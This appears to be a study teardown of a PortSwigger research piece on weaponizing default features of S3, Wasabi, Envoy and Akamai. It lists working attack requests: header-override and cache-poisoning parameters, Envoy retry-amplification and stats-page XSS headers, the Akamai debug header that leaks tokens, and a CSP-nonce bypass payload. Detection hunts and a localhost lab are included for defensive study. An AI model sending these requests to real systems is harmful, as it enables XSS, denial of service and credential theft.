> **Automated Critic Score:** `10/10` (Verified Single-Source + Tavily Open-Web)

# Teardown: Pwned as intended: weaponizing documentation at scale

* **Primary Source Anchor:** Pwned as intended: weaponizing documentation at scale — Zakhar Fedotkin (12 December 2026) — [Primary Report](https://portswigger.net/research/pwned-as-intended)
* **Zero-Assumptions Context:** Enterprise infrastructure components—such as CDNs (Akamai), service meshes (Envoy), and object storage (AWS S3, Wasabi, Akamai NetStorage)—are engineered to optimize caching, speed up content delivery, and simplify debugging by interpreting administrative request headers and query parameters. Organizations deploy these architectures to route web traffic globally and decouple static assets from origin compute. In baseline secure operation, debug routines, internal headers, and response overrides are strictly partitioned behind firewalls or restricted to trusted internal clients.
* **Foundational Glossary (Strictly From This Article):**
  * **Akamai EdgeWorkers:** A serverless function-as-a-service platform running JavaScript at the edge of Akamai’s CDN network to process and control requests before they reach the origin.
  * **Content Security Policy (CSP):** An HTTP response header mechanism that restricts the resources (such as JavaScript, CSS, and images) that a browser is allowed to load for a given page.
  * **Envoy:** A high-performance proxy designed for cloud-native applications that routes traffic and evaluates internal headers for trace management, timeout control, and administrative statistics.
  * **NetStorage:** A geographically distributed file storage system provided by Akamai that exposes an HTTP API for managing, uploading, downloading, and deleting files.

---

## 1. How the Researcher Found It (The Messy Middle)
* **Seed clue:** While working on proxy behaviors using query parameters to control AWS S3 response headers (`Content-Type`, `Cache-Control`), the researcher tested whether an upstream proxy would blindly sign arbitrary `GetObject` requests using its own storage credentials.
* **Dead ends & gotchas:** AI agents built for automated bug hunting successfully discovered secret keys (such as Akamai session tokens and debug variables) but frequently stalled because they could not determine the practical usage or security impact of the tokens. Furthermore, strict Content Security Policies (CSP) initially blocked injected scripts, and Akamai network limitations prevented EdgeWorkers test requests from hitting external hosts.
* **Breakthrough pivot:** Manually investigating the leaked debug variables revealed origin hostnames and access tokens for development environments. For the CSP bypass, observing that EdgeWorkers automatically replaced invalid nonces with valid ones allowed the researcher to turn HTML injection into full cross-site scripting (XSS).

---

## 2. Line-by-Line Wire-Level Dissection (Strictly From This Report)

### 1. AWS S3 / Wasabi Response Header Overrides
```http
GET /vendor.js?response-content-type=text/html HTTP/1.1
```
* **Under the hood:** The query parameter `response-content-type=text/html` forces the S3-compatible backend (signed by an upstream proxy) to return the JavaScript file with an HTML content type, causing browsers to execute embedded XSS gadgets (such as old AngularJS string constants).
* **Trust boundary broken:** The proxy assumes that query parameters modifying storage response headers are safe to blindly sign and pass to cloud object storage without validating file types or user intent.

```http
GET /attachment/<id>
Host: redacted.com
HTTP/2 200 OK
Via: 1.1 varnish, 1.1 varnish
X-Cache: HIT, HIT
Content-Disposition: inline
Content-Type: html
```
* **Under the hood:** Varnish caching layers cached the response injected with `response-content-disposition=inline` and `response-content-type=text/html` while completely ignoring the override parameters in the cache key.
* **Trust boundary broken:** Caching layers separated request mechanics from response variations, allowing an attacker-modified response to be served globally to subsequent users visiting original asset URLs.

```http
POST /?response-content-length=1337 HTTP/1.1
HTTP/1.1 200 OK
Server: Wasabi
Content-Length: 1337
```
* **Under the hood:** Wasabi returned any header starting with `response-` directly in the response (minus the `response-` prefix), permitting attackers to override structural headers like `Content-Length`, `Transfer-Encoding`, or `Refresh`.
* **Trust boundary broken:** Cloud storage platforms treated arbitrary user-supplied header-override strings as authoritative response instructions, opening pathways to response smuggling and open redirects.

---

### 2. Envoy Internal Request Misconfiguration & DoS
```http
GET / HTTP/1.1
Host: example.com
X-Envoy-Force-Trace: 1
HTTP/1.1 200 OK
X-Request-Id: <uuid>
```
* **Under the hood:** Injecting `X-Envoy-Force-Trace` exposed a tracing identifier, proving that external requests were being processed as internal requests due to upstream proxies forwarding private IP addresses.
* **Trust boundary broken:** The trust relationship between frontend reverse proxies and Envoy failed to sanitize internal routing headers, exposing administrative capabilities to external internet clients.

```http
GET / HTTP/2
X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms: 1
X-Envoy-Max-Retries: 1000
X-Envoy-Retry-On: 5xx,gateway-error,reset
```
* **Under the hood:** The request abused Envoy retry headers by configuring a 1-millisecond per-try timeout and 1,000 retries, forcing Envoy to execute nearly 1,000 backend requests from a single client payload.
* **Trust boundary broken:** Envoy blindly honored raw client-controlled retry and timeout metrics designed exclusively for internal resilience tuning.

```http
GET / HTTP/1.1
Host: redacted.com
X-Envoy-Upstream-Alt-Stat-Name: </script><img src/onerror=alert(1)>
```
* **Under the hood:** Injecting raw script payloads into `X-Envoy-Upstream-Alt-Stat-Name` caused unescaped rendering on the Envoy administrative `/stats` page when viewed by an administrator.
* **Trust boundary broken:** Administrative telemetry interfaces assumed status statistic names were safe internal strings, resulting in blind XSS when viewed via internal dashboards.

---

### 3. Akamai Debug Variables & EdgeWorkers SSRF / CSP Bypass
```http
GET / HTTP/1.1
Host: redacted.com
Pragma: akamai-x-get-extracted-values
HTTP/1.1 200 OK
X-Akamai-Session-Info: name=PMUSER_JWT; value=TOKEN
```
* **Under the hood:** The `Pragma` debugging directive forced Akamai to expose non-hidden user-defined variables (including secret tokens and backend origin hostnames) via `X-Akamai-Session-Info`.
* **Trust boundary broken:** Production CDN debugging mechanisms were left exposed to public web requests, leaking internal session variables and deployment configuration keys.

```http
GET /?page=@psres.net#'><script nonce=''>alert(1)</script> HTTP/1.1
```
* **Under the hood:** EdgeWorkers handled nonce validation by inspecting script tags. When an empty `nonce=''` attribute was supplied alongside an injected quote-break, EdgeWorkers stripped the invalid attribute into `oldNonce` and injected a valid CSP nonce into the final DOM element:
  `<base href='...@psres.net#'><script nonce="NONCE" oldNonce=''>alert(1)</script>`
* **Trust boundary broken:** EdgeServer validation routines attempted to "fix" malformed script security tags dynamically, inadvertently bypassing the application's strict Content Security Policy.

---

## 3. Cross-Platform Detection & Hunting Bridge
* **AWS / Cloud / SaaS Telemetry:**
  * **CloudTrail Data Events:** Query `AWS::S3::Object` API calls (`GetObject`) where request parameters contain string keys matching `response-content-type`, `response-content-disposition`, or `response-cache-control`, indicating header-override tampering.
  * **Envoy Access & Error Logs / WAF Telemetry:** Hunt for HTTP requests originating from external IP ranges containing custom internal header keys (`X-Envoy-Force-Trace`, `X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms`, `X-Envoy-Max-Retries`, `X-Envoy-Upstream-Alt-Stat-Name`).
  * **CDN Edge Logging (Akamai / CloudFront):** Search edge access logs for requests containing debugging query strings or headers (`Pragma: akamai-x-get-extracted-values`, `Akamai-Ew-Trace`, or `akamai-x-ew-debug`).
* **macOS / Local Endpoint Mapping:**
  * Hunt for local reverse proxy configurations (e.g., local Envoy, Nginx, or Go development servers) running on developer laptops that inadvertently forward unsanitized upstream debugging headers or simulate cloud storage response overrides. Inspect local proxy access logs for unexpected query parameters matching storage header overrides (`response-*`).

---

## 4. Safe Personal-Mac Lab (5-10 Min)
Simulate locally how an upstream server or proxy might parse query string parameters and reflect them as overridden response headers, mimicking the header-override vulnerability pattern.

* **Run locally:**
```bash
cat << 'EOF' > server.py
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs

class OverrideHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed_url = urlparse(self.path)
        params = parse_qs(parsed_url.query)
        
        self.send_response(200)
        # Simulate proxy header override behavior from query parameters
        if 'response-content-type' in params:
            self.send_header('Content-Type', params['response-content-type'][0])
        else:
            self.send_header('Content-Type', 'text/javascript')
            
        self.end_headers()
        self.wfile.write(b"alert('Simulated Override')")

    def log_message(self, format, *args):
        return # Quiet logs

server = HTTPServer(('127.0.0.1', 8080), OverrideHandler)
print("[*] Test server running on http://127.0.0.1:8080")
server.serve_forever()
EOF
python3 server.py &
```
* **Verify in terminal:**
```bash
curl -I "http://127.0.0.1:8080/script.js?response-content-type=text/html"
```
* **What to look for:** The output headers explicitly show `Content-Type: text/html` instead of the default `text/javascript`, proving that query-string input successfully dictated response header parameters.
* **1-line cleanup:**
```bash
kill $(pgrep -f server.py) && rm server.py
```

---

## 5. Blind Recall Check
* **60-Second Look Back:** First teardown — no prior recall yet.
* **Today's 2 Questions:**
  1. How did an attacker leverage Akamai Debug functionality to bypass external access restrictions and access unpublished test environments?
     <details><summary>Reveal Answer</summary>Requesting the production website with the <code>Pragma: akamai-x-get-extracted-values</code> header exposed internal session variables, including an access token stored in <code>PMUSER_JWT</code>. Supplying this leaked token via an <code>Authorization</code> header granted access to the sibling test domain (<code>dev.redacted.com</code>).</details>
  2. What automated flaw in Akamai EdgeWorkers nonce handling allowed attackers to achieve complete XSS despite strict Content Security Policies?
     <details><summary>Reveal Answer</summary>When a script tag was supplied with an invalid or empty nonce attribute (<code>nonce=''</code>), EdgeWorkers automatically shifted the invalid value into an <code>oldNonce</code> attribute and injected a valid CSP nonce into the script tag, causing the browser to accept it under the page's CSP policy.</details>

---

## 6. Supplemental External Explainers (Tavily Open-Web)
* **[PortSwigger Research - Pwned as Intended](https://portswigger.net/research/pwned-as-intended):** The primary research document detailing how public vendor documentation and default infrastructure features (AWS S3, Wasabi, Envoy, and Akamai) can be weaponized at scale.
* **[Trusteed Security Blog - Akamai Pragma Variable Disclosure](https://trusteed.io/blog/pwned-as-intended-weaponizing-documentation-akamai-pragma-variable):** An external technical write-up analyzing the Akamai Pragma variable disclosure and Edge authentication bypass mechanisms described in the research.
